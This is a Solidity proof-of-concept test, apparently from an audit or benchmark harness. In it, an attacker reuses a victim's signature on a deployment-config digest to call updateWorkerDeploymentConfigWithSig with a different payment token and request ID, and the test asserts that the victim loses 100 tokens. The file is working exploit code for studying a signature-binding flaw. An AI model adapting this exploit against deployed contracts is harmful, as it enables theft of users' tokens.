// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9018_L03_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    address victim;
    address attacker;
    address worker;
    MockERC20 tokenB;
    bytes32 project1;
    bytes32 project2;
    bytes32 req1;
    bytes32 req2;
    string constant CONFIG = "config1";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xA77A);
        worker = address(0xCAFE);
        tokenB = new MockERC20();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(tokenB));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayments();
        _fundAndApprove();
        _createRequests();
        bytes memory sig = _signConfig();
        _attack(sig);
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(tokenB));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setCreateAgentTokenCost(address(tokenB), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1e18);
        blueprint.setUpdateCreateAgentTokenCost(address(tokenB), 100e18);
    }

    function _fundAndApprove() private {
        mockToken.mint(victim, 1000e18);
        tokenB.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        tokenB.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _createRequests() private {
        project1 = keccak256("project1");
        project2 = keccak256("project2");
        vm.startPrank(victim);
        req1 = blueprint.createAgentWithToken(project1, "proposal1", address(0), "server", address(mockToken));
        req2 = blueprint.createAgentWithToken(project2, "proposal2", address(0), "server", address(mockToken));
        vm.stopPrank();

        vm.startPrank(worker);
        blueprint.submitDeploymentRequest(project1, req1);
        blueprint.submitDeploymentRequest(project2, req2);
        vm.stopPrank();
    }

    function _signConfig() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(project1, CONFIG, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _attack(bytes memory sig) private {
        uint256 beforeBal = tokenB.balanceOf(victim);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(tokenB), project1, req2, CONFIG, sig);
        uint256 afterBal = tokenB.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "victim did not lose tokenB");
    }
}
